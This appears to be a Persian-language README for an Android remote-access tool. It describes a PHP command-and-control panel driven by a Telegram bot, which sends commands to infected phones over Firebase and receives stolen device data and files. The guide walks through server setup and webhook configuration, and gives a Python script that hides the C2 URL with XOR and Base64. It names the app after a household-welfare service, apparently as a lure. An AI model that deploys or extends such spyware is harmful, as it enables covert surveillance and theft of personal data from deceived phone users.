<img width="1280" height="720" alt="edit-the-landscape-cyberpunk" src="https://github.com/user-attachments/assets/5a1d56ce-fa38-45aa-9dfc-6ac9c5cb1b0d" />

# C2 Panel + Android Client (B4A)

پنل PHP + کلاینت اندروید با کانال FCM و کنترل از ربات تلگرام.

---

## ساختار پروژه

```
├── C2/                         ← سرور (روی هاست آپلود می‌شود)
│   ├── chalim.php              # تنظیمات اصلی (توکن بات، Firebase، ادمین)
│   ├── panel.php               # پنل / منطق ربات + دریافت Webhook تلگرام
│   ├── Received.php            # دریافت دیتا از کلاینت‌ها
│   ├── file.php                # آپلود فایل
│   ├── index.php               # تست Access Token فایر‌بیس
│   ├── gallery_api.php
│   ├── webapp.html / webapp_api.php
│   ├── data/                   # وضعیت، لاگ، کانفیگ سبک
│   ├── user/                   # دیتای هر دستگاه
│   └── vendor/                 # firebase/php-jwt
│
└── Client/                     ← سورس B4A (فقط روی سیستم خودت)
    ├── aventer.b4a
    ├── ServerLink.bas          # لینک سرور (XOR+Base64 → GetLink)
    ├── FirebaseMessaging.bas
    ├── Myfun.bas
    ├── SendServer.bas
    ├── SendRequest.bas
    ├── Files/
    │   └── sudoport.txt        # تاپیک FCM (مثلاً Main-port)
    └── google-services.json
```

`Client/` را روی سرور نگذار. فقط `C2/` آپلود می‌شود.

---

## جریان کار

```
[ربات تلگرام]
       │  Webhook (HTTPS POST)
       ▼
 [panel.php]  ──FCM──►  [کلاینت اندروید]
                              │
                              │  HTTP POST
                              ▼
                        [Received.php]
                              │
                              ▼
                      (ذخیره + تلگرام)
```

- دستور: تلگرام → **Webhook** → `panel.php` → Firebase FCM → گوشی  
- نتیجه: گوشی → `Received.php` (و فایل‌ها به `file.php`) → ذخیره / تلگرام  

آدرس پست کلاینت:
```
https://DOMAIN/Main-port/Received.php
```
(`Main-port` = مقدار `sudoport` / `$sudo_port`)

---

## پیش‌نیازها

**سرور:** PHP 8.x + cURL + OpenSSL، Composer، **HTTPS اجباری** (برای Webhook تلگرام و FCM)  
**کلاینت:** B4A 12.8+، لایبرری‌های FirebaseNotifications، OkHttpUtils2، Phone، JavaObject، ...  
**سرویس:** پروژه Firebase (Cloud Messaging) + ربات تلگرام

---

## ۱. آماده‌سازی سرور

### ۱.۱ آپلود
محتوای پوشه `C2` را روی هاست بگذار، ترجیحاً داخل پوشه‌ای هم‌نام `$sudo_port`:

```
public_html/
└── Main-port/
    ├── chalim.php
    ├── panel.php
    ├── Received.php
    ├── file.php
    ├── ...
    ├── data/
    ├── user/
    └── vendor/
```

مجوز:
```bash
chmod -R 755 Main-port
chmod -R 777 Main-port/data Main-port/user
```

### ۱.۲ Composer
داخل پوشه روی سرور:
```bash
composer install
```

### ۱.۳ تنظیم `chalim.php`

```php
<?php
$bot_token   = "TOKEN_ربات";
$sudo_port   = "Main-port";                 // باید با sudoport.txt یکی باشد
$dev_id      = "YourName";
$dev_name    = "YourName";
$sudo_user   = ["CHAT_ID", "-100GROUP"];
$id_sender   = "CHAT_ID";

date_default_timezone_set("Asia/Tehran");

$start_date  = "2026/01/01";
$end_date    = "2026/12/31";

$file        = "your-project-firebase-adminsdk.json";
$project_id  = "your-firebase-project-id";
?>
```

از روی `chalim.example.php` بساز و فایل واقعی را commit نکن.

---

## ۲. Webhook تلگرام (الزامی)

`panel.php` آپدیت‌های تلگرام را از **`php://input`** می‌خواند؛ یعنی ربات باید روی **Webhook** باشد، نه long-polling.

### ۲.۱ ساخت ربات
1. در تلگرام به [@BotFather](https://t.me/BotFather) برو  
2. `/newbot` → نام و یوزرنیم بده  
3. توکن را کپی کن و در `chalim.php` داخل `$bot_token` بگذار  

### ۲.۲ ست کردن Webhook
آدرس Webhook باید **HTTPS** و دقیقاً به `panel.php` اشاره کند:

```
https://DOMAIN/Main-port/panel.php
```

در مرورگر یا ترمینال:

```bash
curl "https://api.telegram.org/bot<TOKEN>/setWebhook?url=https://DOMAIN/Main-port/panel.php"
```

پاسخ موفق چیزی شبیه این است:
```json
{"ok":true,"result":true,"description":"Webhook was set"}
```

### ۲.۳ بررسی وضعیت Webhook
```bash
curl "https://api.telegram.org/bot<TOKEN>/getWebhookInfo"
```

باید `url` همان آدرس `panel.php` باشد و `last_error_message` خالی/بدون خطای تکراری.

### ۲.۴ حذف Webhook (در صورت نیاز)
```bash
curl "https://api.telegram.org/bot<TOKEN>/deleteWebhook"
```

### ۲.۵ نکات Webhook
| مورد | توضیح |
|------|--------|
| HTTPS | تلگرام فقط URL امن قبول می‌کند (گواهی معتبر) |
| مسیر | باید به `panel.php` بخورد، نه روت خالی |
| پورت | 443 / 80 / 88 / 8443 |
| ادمین | Chat ID خودت را در `$sudo_user` بگذار؛ فقط همان‌ها دستور می‌گیرند |
| تداخل | اگر جایی `getUpdates` می‌زنی، Webhook قطع می‌شود — فقط یکی |

بعد از ست شدن Webhook، هر پیام/کال‌بک ربات به `panel.php` POST می‌شود و همان‌جا پردازش می‌گردد.

---

## ۳. راه‌اندازی Firebase

### ۳.۱ پروژه
1. [Firebase Console](https://console.firebase.google.com/) → Add project  
2. Project ID را یادداشت کن

### ۳.۲ Cloud Messaging
Build → Cloud Messaging (در صورت نیاز API را در Google Cloud هم فعال کن)

### ۳.۳ Service Account (برای PHP)
1. Project Settings → Service accounts  
2. Generate new private key → JSON  
3. فایل را داخل پوشه سرور (`Main-port/`) بگذار  
4. نام فایل را در `$file` و Project ID را در `$project_id` بنویس

### ۳.۴ اپ اندروید
1. Add app → Android  
2. Package name باید با B4A یکی باشد (در این پروژه نمونه: `matinlurd.appspot.com`)  
3. `google-services.json` را در `Client/` قرار بده

### ۳.۵ تست توکن
مرورگر:
```
https://DOMAIN/Main-port/index.php
```
اگر Access Token چاپ شد، اتصال PHP ↔ Firebase درست است.  
(در `index.php` مسیر JSON را با `$file` هماهنگ کن.)

---

## ۴. کانفیگ کلاینت B4A

### ۴.۱ باز کردن
`Client/aventer.b4a` را در B4A باز کن و لایبرری‌های لازم را فعال کن.

### ۴.۲ لینک سرور — `ServerLink.bas` (XOR + Base64)

لینک پایهٔ C2 دیگر plain Base64 نیست؛ با XOR و بعد Base64 داخل `ENC` ذخیره می‌شود و در runtime با `ServerLink.GetLink` برمی‌گردد.

```b4a
Private Const ENC As String = "...."   ' خروجی اسکریپت زیر
Private Const KEY As String = "MickeyMouse"

Public Sub GetLink As String
    ' DecodeBase64(ENC) → XOR با KEY → URL
End Sub
```

ساخت `ENC` برای دامنهٔ جدید:

```python
import base64
url = b"https://example.com/"   # اسلش آخر را نگه دار اگر لازم است
key = b"MickeyMouse"
enc = base64.b64encode(bytes([b ^ key[i % len(key)] for i, b in enumerate(url)])).decode()
print(enc)
```

خروجی را جای `ENC` بگذار → Clean + Compile. مسیر نهایی درخواست‌ها:
`{GetLink}/{sudoport}/Received.php`

#### عوض کردن لینک‌ها (خلاصه)

| چه چیزی | کجا | نیاز به rebuild؟ |
|---------|-----|------------------|
| دامنه / آدرس پایهٔ C2 | `B4a/ServerLink.bas` → `ENC` (با اسکریپت بالا) | بله |
| صفحهٔ WebView اول | `{GetLink}/{sudoport}/link.txt` روی سرور (یک خط، URL صفحه) | خیر |
| تاپیک FCM / پوشه | `Files/sudoport.txt` + `$sudo_port` در `chalim.php` | کلاینت اگر sudoport عوض شد بله |

فقط دامنه عوض شد → `ENC` جدید بساز، پوش کن، APK بساز.  
فقط صفحهٔ لود اولیه عوض شد → همان `link.txt` روی هاست را ویرایش کن.

### ۴.۳ تاپیک FCM — `Files/sudoport.txt`
محتوا فقط یک خط، بدون فاصله اضافه:
```
Main-port
```
باید دقیقاً برابر `$sudo_port` در `chalim.php` باشد.

### ۴.۴ Package و برچسب
```b4a
#ApplicationLabel: معیشتی خانوار
```
Package Name در Build Configurations = همان ثبت‌شده در Firebase.

### ۴.۵ Build
Clean Project → Compile. APK را نصب کن و مجوزها را بده.

---

## ۵. چینش پیشنهادی برای گیت‌هاب

```
repo/
├── C2/
│   ├── chalim.example.php
│   ├── panel.php
│   ├── Received.php
│   └── ...
├── Client/
│   ├── aventer.b4a
│   ├── ServerLink.bas
│   └── Files/sudoport.txt
├── README.md
└── .gitignore
```

روی سرور فقط محتوای `C2` (یا پوشه `Main-port`) می‌رود؛ `Client` فقط لوکال می‌ماند.

---

## ۶. چک‌لیست

- [ ] `chalim.php` پر شده (توکن، sudo_port، project_id، مسیر JSON)  
- [ ] JSON سرویس‌اکانت روی سرور است  
- [ ] `composer install`  
- [ ] `data/` و `user/` قابل نوشتن  
- [ ] **Webhook تلگرام روی `panel.php` ست شده** (`getWebhookInfo` OK)  
- [ ] `index.php` توکن Firebase برمی‌گرداند  
- [ ] `ServerLink.bas` — `ENC` با XOR+Base64 و `GetLink` درست  
- [ ] `sudoport.txt` = `$sudo_port`  
- [ ] `google-services.json` و Package Name هماهنگ با Firebase  
- [ ] HTTPS فعال  

---

## ۷. امنیت قبل از Push

این‌ها را commit نکن (در `.gitignore`):

```
C2/chalim.php
C2/*firebase-adminsdk*.json
Client/google-services.json
Client/KeySing.keystore
C2/data/
C2/user/
C2/vendor/
*.log
```

نمونه کانفیگ: `chalim.example.php`

---

## ۸. عیب‌یابی

| مشکل | بررسی |
|------|--------|
| ربات جواب نمی‌دهد | Webhook ست شده؟ `getWebhookInfo`؛ توکن درست؟ Chat ID در `$sudo_user`؟ |
| خطای SSL در Webhook | گواهی HTTPS معتبر روی دامنه |
| FCM نمی‌رسد | `$sudo_port` و `sudoport.txt` یکی + `google-services.json` |
| توکن Firebase خالی | مسیر JSON و اعتبار کلید |
| کلاینت وصل نمی‌شود | `ENC`/`GetLink`، مسیر `/{sudoport}/Received.php`، HTTPS، `link.txt` |
| تداخل getUpdates | همزمان با Webhook استفاده نکن؛ یکی را پاک کن |

---

استفاده و مسئولیت با خودت است.
"# Mickey-Mouse" 
"# Mickey-Mouse"
